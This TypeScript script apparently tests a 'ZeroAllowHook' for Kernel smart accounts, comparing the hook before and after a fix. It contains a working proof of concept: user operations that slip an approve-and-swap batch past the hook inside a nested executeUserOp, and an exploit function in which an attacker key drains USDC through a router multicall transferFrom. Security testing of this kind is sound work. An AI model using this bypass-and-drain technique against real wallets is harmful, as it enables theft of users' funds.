import { readFileSync } from 'node:fs'
import {
  concatHex,
  decodeErrorResult,
  encodeAbiParameters,
  encodeFunctionData,
  encodePacked,
  formatEther,
  keccak256,
  maxUint256,
  parseAbi,
  parseAbiParameters,
  parseEther,
  parseEventLogs,
  toHex,
  zeroAddress,
  type Address,
  type Hex,
} from 'viem'
import { privateKeyToAccount } from 'viem/accounts'
import { CREATE2_DEPLOYER, compileCalls, erc20Abi, hookAbi, PERMIT2, type Call } from '../packages/core/src/index.js'
import { addr, deployRaw, hegota, keys, pub, wallet } from './lib.js'
import { setup } from './setup.js'

const EP: Address = '0x0000000071727De22E5E9d8BAf0edAc6f37da032'
const EP_SALT: Hex = '0x90d8084deab30c2a37c45e8d47f49f2f7965183cb6990a98943ef94940681de3'
const MAINNET_KERNEL = 'd6cedde84be40893d153be9d467cd6ad37875b28'
const OLD_HOOK: Address = '0x91c85028A449D2601F83dDA82491f519b7318e12'
const BATCH: Hex = `0x01${'00'.repeat(31)}`

const d = await setup()
const k = JSON.parse(readFileSync(new URL('../vectors/kernel.json', import.meta.url), 'utf8'))
const w = wallet(keys.deployer)
const me = addr(keys.deployer)
const attacker = addr(keys.attacker)
const owner = privateKeyToAccount(keccak256(concatHex([keys.deployer, toHex('kernel-owner')])))

const tx = async (to: Address, data: Hex, value = 0n) => {
  const hash = await w.sendTransaction({ to, data, value, chain: hegota })
  const r = await pub.waitForTransactionReceipt({ hash, timeout: 600_000 })
  if (r.status !== 'success') throw new Error(`tx ${hash} failed`)
  return { hash, r }
}

if (!(await pub.getCode({ address: EP }))) {
  const { hash } = await tx(CREATE2_DEPLOYER, concatHex([EP_SALT, k.entryPointInit]))
  console.log(`  deployed EntryPoint v0.7 ${EP}  tx ${hash}`)
}
if ((await pub.getCode({ address: EP }))?.toLowerCase() !== k.entryPoint.toLowerCase()) throw new Error('EntryPoint runtime differs from mainnet')
const kernel = await deployRaw('kernel v3.3', k.kernel)
const ecdsa = await deployRaw('ecdsaValidator', k.ecdsaValidator)
const ecdsa2 = await deployRaw('ecdsaValidator2', k.ecdsaValidator, keccak256(toHex('second validator')))
const factory = await deployRaw('kernelFactory', k.factory.replace(new RegExp(MAINNET_KERNEL, 'i'), kernel.slice(2).toLowerCase()) as Hex)
const hook = d.hook

const epAbi = parseAbi([
  'struct PackedUserOperation { address sender; uint256 nonce; bytes initCode; bytes callData; bytes32 accountGasLimits; uint256 preVerificationGas; bytes32 gasFees; bytes paymasterAndData; bytes signature; }',
  'function handleOps(PackedUserOperation[] ops, address beneficiary)',
  'function getUserOpHash(PackedUserOperation op) view returns (bytes32)',
  'function getNonce(address sender, uint192 key) view returns (uint256)',
  'event UserOperationEvent(bytes32 indexed userOpHash, address indexed sender, address indexed paymaster, uint256 nonce, bool success, uint256 actualGasCost, uint256 actualGasUsed)',
  'event UserOperationRevertReason(bytes32 indexed userOpHash, address indexed sender, uint256 nonce, bytes revertReason)',
])
const kernelAbi = parseAbi([
  'struct PackedUserOperation { address sender; uint256 nonce; bytes initCode; bytes callData; bytes32 accountGasLimits; uint256 preVerificationGas; bytes32 gasFees; bytes paymasterAndData; bytes signature; }',
  'function initialize(bytes21 root, address hook, bytes validatorData, bytes hookData, bytes[] initConfig)',
  'function execute(bytes32 mode, bytes executionCalldata) payable',
  'function executeUserOp(PackedUserOperation op, bytes32 userOpHash) payable',
  'function changeRootValidator(bytes21 root, address hook, bytes validatorData, bytes hookData) payable',
  'function createAccount(bytes data, bytes32 salt) payable returns (address)',
  'function accountId() view returns (string)',
])
const routerAbi = parseAbi(['function swapExactIn(address,address,uint256,uint256,address) returns (uint256)', 'function multicall(address target, bytes data) returns (bytes)'])
const root = (v: Address) => encodePacked(['uint8', 'address'], [1, v])
const executions = parseAbiParameters('(address target, uint256 value, bytes callData)[]')
const execute = (calls: Call[]) =>
  encodeFunctionData({ abi: kernelAbi, functionName: 'execute', args: [BATCH, encodeAbiParameters(executions, [calls.map((c) => ({ target: c.to, value: c.value ?? 0n, callData: c.data }))])] })
const SEL_EXECUTE_USER_OP: Hex = '0x8dd7712f'
const hooked = (inner: Hex) => concatHex([SEL_EXECUTE_USER_OP, inner])
const allowance = (a: Address) => pub.readContract({ address: d.usdc, abi: erc20Abi, functionName: 'allowance', args: [a, d.router] })
const usdc = (a: Address) => pub.readContract({ address: d.usdc, abi: erc20Abi, functionName: 'balanceOf', args: [a] })
const dapp = (a: Address): Call[] => [
  { to: d.usdc, data: encodeFunctionData({ abi: erc20Abi, functionName: 'approve', args: [d.router, maxUint256] }) },
  { to: d.router, data: encodeFunctionData({ abi: routerAbi, functionName: 'swapExactIn', args: [d.usdc, d.weth, parseEther('10'), 0n, a] }) },
]
const why = (data: Hex) => {
  try {
    const e = decodeErrorResult({ abi: hookAbi, data })
    return `${e.errorName}(${e.args?.map(String).join(', ') ?? ''})`
  } catch {
    return data.slice(0, 10)
  }
}

async function account(label: string, rootHook: Address): Promise<Address> {
  const init = encodeFunctionData({ abi: kernelAbi, functionName: 'initialize', args: [root(ecdsa), rootHook, owner.address, '0x', []] })
  const salt = keccak256(toHex(`${label}-${Date.now()}`))
  const { result } = await pub.simulateContract({ account: me, address: factory, abi: kernelAbi, functionName: 'createAccount', args: [init, salt] })
  await tx(factory, encodeFunctionData({ abi: kernelAbi, functionName: 'createAccount', args: [init, salt] }), parseEther('0.0002'))
  await tx(d.usdc, encodeFunctionData({ abi: parseAbi(['function mint(address,uint256)']), functionName: 'mint', args: [result, parseEther('1000')] }))
  return result
}

async function userOp(sender: Address, callData: Hex) {
  const gasPrice = await pub.getGasPrice()
  const op = {
    sender,
    nonce: await pub.readContract({ address: EP, abi: epAbi, functionName: 'getNonce', args: [sender, 0n] }),
    initCode: '0x' as Hex,
    callData,
    accountGasLimits: toHex((1_000_000n << 128n) | 2_000_000n, { size: 32 }),
    preVerificationGas: 100_000n,
    gasFees: toHex((gasPrice << 128n) | (gasPrice * 2n), { size: 32 }),
    paymasterAndData: '0x' as Hex,
    signature: '0x' as Hex,
  }
  const opHash = await pub.readContract({ address: EP, abi: epAbi, functionName: 'getUserOpHash', args: [op] })
  op.signature = await owner.sign({ hash: opHash })
  const { hash, r } = await tx(EP, encodeFunctionData({ abi: epAbi, functionName: 'handleOps', args: [[op], me] }))
  const logs = parseEventLogs({ abi: epAbi, logs: r.logs })
  const ev = logs.find((l) => l.eventName === 'UserOperationEvent')
  const rev = logs.find((l) => l.eventName === 'UserOperationRevertReason')
  return { hash, opHash, success: ev?.eventName === 'UserOperationEvent' && ev.args.success, reason: rev?.eventName === 'UserOperationRevertReason' ? why(rev.args.revertReason) : '' }
}

async function exploit(a: Address) {
  try {
    await pub.simulateContract({ account: attacker, address: d.router, abi: routerAbi, functionName: 'multicall', args: [d.usdc, encodeFunctionData({ abi: erc20Abi, functionName: 'transferFrom', args: [a, attacker, 1n] })] })
  } catch {
    return `reverts, keeps ${formatEther(await usdc(a))} USDC`
  }
  const loot = await usdc(a)
  const hash = await wallet(keys.attacker).sendTransaction({
    to: d.router,
    data: encodeFunctionData({ abi: routerAbi, functionName: 'multicall', args: [d.usdc, encodeFunctionData({ abi: erc20Abi, functionName: 'transferFrom', args: [a, attacker, loot] })] }),
    gas: 250_000n,
    chain: hegota,
  })
  await pub.waitForTransactionReceipt({ hash, timeout: 600_000 })
  return `drained ${formatEther(loot)} USDC  tx ${hash}`
}

const id = await pub.readContract({ address: kernel, abi: kernelAbi, functionName: 'accountId' })
console.log(`\n=== real Kernel ${id} ${kernel}, EntryPoint v0.7 ${EP}, ECDSA validator ${ecdsa}, factory ${factory}`)

const A = await account('hooked', hook)
console.log(`\n--- account ${A}, root validator hooked with ZeroAllowHook ${hook} from creation`)
let r = await userOp(A, hooked(execute(dapp(A))))
console.log(`   dApp batch as a user operation: success=${r.success} ${r.reason}  tx ${r.hash}`)
r = await userOp(A, hooked(execute(compileCalls({ sender: A, seal: d.seal, permit2: PERMIT2, calls: dapp(A) }).calls)))
console.log(`   compiled by zeroallow: success=${r.success}, allowance left ${formatEther(await allowance(A))}  tx ${r.hash}`)
console.log(`   exploit: ${await exploit(A)}`)

for (const [label, h] of [['before this fix', OLD_HOOK], ['now', hook]] as const) {
  const B = await account(`adopt-${label}`, zeroAddress)
  console.log(`\n--- account ${B}, created without a hook (the SDK default), adopts ZeroAllowHook ${h} (${label})`)
  const first = await userOp(B, execute([{ to: d.usdc, data: encodeFunctionData({ abi: erc20Abi, functionName: 'transfer', args: [B, 1n] }) }]))
  console.log(`   an ordinary user operation, hash ${first.opHash}  tx ${first.hash}`)
  const adopt = await userOp(B, encodeFunctionData({ abi: kernelAbi, functionName: 'changeRootValidator', args: [root(ecdsa2), h, owner.address, '0x'] }))
  console.log(`   changeRootValidator(second ECDSA validator, hook): success=${adopt.success}  tx ${adopt.hash}`)
  const inner = { sender: zeroAddress, nonce: 0n, initCode: '0x' as Hex, callData: concatHex(['0x00000000', execute(dapp(B))]), accountGasLimits: toHex(0n, { size: 32 }), preVerificationGas: 0n, gasFees: toHex(0n, { size: 32 }), paymasterAndData: '0x' as Hex, signature: '0x' as Hex }
  const nested = await userOp(B, hooked(encodeFunctionData({ abi: kernelAbi, functionName: 'executeUserOp', args: [inner, first.opHash] })))
  console.log(`   dApp batch hidden in executeUserOp(op, old hash): success=${nested.success} ${nested.reason}, allowance ${(await allowance(B)) === maxUint256 ? 'max' : formatEther(await allowance(B))}  tx ${nested.hash}`)
  console.log(`   exploit: ${await exploit(B)}`)
}
